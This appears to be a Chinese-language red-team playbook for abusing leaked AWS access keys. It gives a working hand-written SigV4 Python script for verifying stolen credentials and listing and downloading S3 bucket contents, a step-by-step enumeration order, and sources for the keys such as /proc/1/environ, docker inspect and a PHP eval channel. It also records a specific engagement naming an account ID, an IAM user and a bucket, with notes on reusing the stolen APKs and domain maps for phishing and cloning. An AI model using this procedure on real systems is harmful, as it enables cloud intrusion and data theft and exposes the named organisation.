## 场景

应用侧（容器环境变量 / crontab eval 通道 / /proc/1/environ / .env）泄露出 AWS 长期 AK/SK，
但执行机没有 aws cli、也没有 boto3。用 ~100 行 Python + requests 自写 SigV4 即可直接验证凭据
并只读接管 S3 桶，不需要装任何云 SDK。

典型受害面：**应用分发桶**（APK、前端 abPack 源码/资源 zip、域名映射 JSON、静态资源），
桶通常只允许特定 IAM 用户 GetObject，CloudFront 只是前置，拿到 AK 等于绕过 CDN 直取源站对象。

## 关键实现点（SigV4）

1. canonical request = `method\ncanonicalURI\ncanonicalQuery\ncanonicalHeaders\nsignedHeaders\nsha256(payload)`
2. **S3 必须显式加 header `x-amz-content-sha256: <sha256(body)>`**，否则返回 400
   `InvalidRequest` / "Missing required header for this request"。
3. canonicalQuery 与 path 的每个 segment 用 `quote(safe='-_.~')`；continuation-token 里的
   `+ / =` 必须转成 `%2B %2F %3D`。二次编码是 SignatureDoesNotMatch 的头号原因。
4. canonicalHeaders 里 header 名全小写、按字典序、每行以 `\n` 结尾（最后一行也要）。
5. IAM 全局端点 iam.amazonaws.com 固定用 us-east-1 签名；STS 用区域端点
   `sts.<region>.amazonaws.com`；S3 用 `s3.<region>.amazonaws.com`（或 virtual-host 形式）。
6. JSON 协议服务（ssm / secretsmanager / kms）必须带
   `content-type: application/x-amz-json-1.1` 与 `x-amz-target`，否则 400/404 会误导成"不存在"。
7. 带 Range 头时，`range` 必须一起进 signedHeaders（脚本里把所有 header 都签进去即可）。

## 最小可用实现（requests，S3 + STS）

```python
import hashlib, hmac, datetime, urllib.parse, requests

REGION = "ap-south-1"
AK = "<REDACTED_AK>"
SK = "<REDACTED_SK>"

def _sign(k, m):
    return hmac.new(k, m.encode(), hashlib.sha256).digest()

def signing_key(sk, date, region, service):
    k = _sign(("AWS4" + sk).encode(), date)
    k = _sign(k, region)
    k = _sign(k, service)
    return _sign(k, "aws4_request")

def _q(s):
    return urllib.parse.quote(str(s), safe="-_.~")

def aws_get(host, path, params=None, service="s3", extra_headers=None, body=b""):
    now = datetime.datetime.utcnow()
    amz = now.strftime("%Y%m%dT%H%M%SZ")
    date = now.strftime("%Y%m%d")
    params = params or {}
    cq = "&".join(f"{_q(k)}={_q(v)}" for k, v in sorted(params.items()))
    headers = {
        "host": host,
        "x-amz-date": amz,
        "x-amz-content-sha256": hashlib.sha256(body).hexdigest(),
    }
    if extra_headers:
        headers.update({k.lower(): v for k, v in extra_headers.items()})
    signed = ";".join(sorted(headers))
    ch = "".join(f"{k}:{headers[k].strip()}\n" for k in sorted(headers))
    cr = "\n".join(["GET", path, cq, ch, signed, headers["x-amz-content-sha256"]])
    scope = f"{date}/{REGION}/{service}/aws4_request"
    sts = "\n".join(["AWS4-HMAC-SHA256", amz, scope,
                     hashlib.sha256(cr.encode()).hexdigest()])
    sig = hmac.new(signing_key(SK, date, REGION, service),
                   sts.encode(), hashlib.sha256).hexdigest()
    headers["Authorization"] = (
        f"AWS4-HMAC-SHA256 Credential={AK}/{scope}, "
        f"SignedHeaders={signed}, Signature={sig}"
    )
    url = f"https://{host}{path}" + (f"?{cq}" if cq else "")
    return requests.get(url, headers=headers, timeout=30, verify=False)

# 1) 验凭据
r = aws_get("sts.ap-south-1.amazonaws.com", "/",
            {"Action": "GetCallerIdentity", "Version": "2011-06-15"}, service="sts")
print(r.status_code, r.text)

# 2) 看桶顶层
r = aws_get("s3.ap-south-1.amazonaws.com", "/api-php-res-bucket",
            {"list-type": "2", "max-keys": "1000", "delimiter": "/"})
print(r.status_code, r.text)

# 3) 取对象（zip/apk 先取文件头）
r = aws_get("s3.ap-south-1.amazonaws.com",
            "/api-php-res-bucket/dev/apk/xxx.apk",
            extra_headers={"range": "bytes=0-63"})
print(r.status_code, r.headers.get("Content-Type"), r.content[:4])
```

> 临时凭证（带 session token）需额外在请求头加 `x-amz-security-token` 并一起签名；长期 AK 不需要。

## 只读接管顺序

`GetCallerIdentity` → `iam:GetUser / ListAttachedUserPolicies`（常 403，说明权限收敛）→
`s3:ListBuckets`（常见 403，不代表无权限，多数是单桶资源账号）→ `HeadBucket` →
`ListObjectsV2(delimiter=/ 看结构 → 逐前缀分页)` →
`GetBucketPolicy / GetBucketAcl / GetBucketLocation`（判断是否桶级公开）→
`GetObject / Range 取敏感样本`（zip、apk、json、sql、bak 优先）。

前缀优先看：`domain/`（业务域名映射）、`abPackBak/`、`dev/`、`uploadfile/`、`sys*`、`runtime/`、`*.zip`、`*.apk`、`*.json`、`*.sql`。

## 判据

- `200 + <GetCallerIdentityResult>` = 密钥有效且拿到账号/Arn/UserId。
- `403 InvalidClientTokenId` = 密钥无效/已吊销（**不是**签名问题）。
- `403 SignatureDoesNotMatch` = 签名实现错（先怀疑二次编码/header 小写/trailing newline）。
- `ListObjectsV2 200 但 ListAllMyBuckets 403` = 典型"单桶最小权限"账号，仍足以定级 high。
- `403` 且 body 含 `no identity-based policy allows the <action>` = 权限边界确证。
- `206 + PK\x03\x04`（zip）或 `application/vnd.android.package-archive` = 拿到真实二进制，不是占位。

## 本次实测结论（task#25 / finding 993）

- 身份：账号 `781970762378`，IAM 用户 `s3-php-res_ZHysI6LSRi`，UserId `AIDA3MEIW5KFCBYDD6ZOC`。
- 桶：`api-php-res-bucket`（ap-south-1），ListObjectsV2 返回 20 个顶层前缀：
  `20261105/ abPackBak/ cc-admin-api/ commonPublic/ dev/ domain/ generate/ qa9f1cdir/ runtime/ sys1..sys9/ test/ uploadfile/`
- 可读内容：
  - `domain/*.json` 55 个，明文业务域名映射，形如 `{"domain":["https://<brand-domain>/api", ...]}`；
  - `abPackBak/` 4 个 zip 共 71,430,671B（前端 abPack 源码/资源包，如 `dev_p1_abPack_cc_1.3.6-20260128.zip`）；
  - `dev/apk/*.apk` 安卓安装包（单个约 21MB，可反编译/二次分发）；
  - `dev/`、`sys1..sys9/`、`uploadfile/` 各已列举 ≥1000 对象（单前缀 26MB–86MB 不等），为生产静态资源。
- 权限边界：`s3:ListAllMyBuckets / GetBucketPolicy / GetBucketAcl / GetBucketLocation /
  GetBucketVersioning`、`iam:*`、`ec2:Describe*`、`lambda:ListFunctions`、`eks:ListClusters`、
  `ssm:DescribeParameters`、`secretsmanager:ListSecrets`、`kms:ListKeys` 全部 403
  `AccessDeniedException`；仅 `sts:GetSessionToken` 200。
- 影响：绕过 CloudFront 直接读取整个应用分发链（客户端 APK + 前端源码包 + 全部站群域名映射），
  可用于后续钓鱼/仿站/反编译找接口与密钥。仅读未写，故定 high。

## 失败时的常见原因

- 400 `Missing required header for this request` → S3 请求漏了 `x-amz-content-sha256`。
- 403 `SignatureDoesNotMatch` → query 二次编码、path 未按 segment 编码、header 未小写/未排序、
  canonicalHeaders 少结尾换行、Host 头与实际 URL host 不一致（代理改写）。
- 403 `AccessDenied` 但 GetCallerIdentity 正常 → 不是桶公开问题，是该 IAM 用户没有被授权这个 action；
  换 action / 换桶，不要死磕。
- 403 响应体是 HTML → 可能经过了 CloudFront / WAF，不代表 S3 不存在。
- 列不出对象但能 GetObject → 账号只有对象级权限，需要先从别处（前端 JS、APK、日志）拿到 key 名。
- 本机走系统代理导致 1006 / ip_banned → `--noproxy "*"` 或 `ProxyHandler({})` 直连。

## 溯源与提权衔接

AK 的常见来源是应用容器：K8s 里 `/proc/1/environ`、`docker inspect`、`.env`、CI 变量、
计划任务里的 PHP eval 通道。拿到 AK 后先做 GetCallerIdentity 定身份，再按上面的只读顺序
画权限边界；同一套部署常有多个相邻桶/相邻 IAM 用户（同名前缀 + 不同后缀），可以横向对照。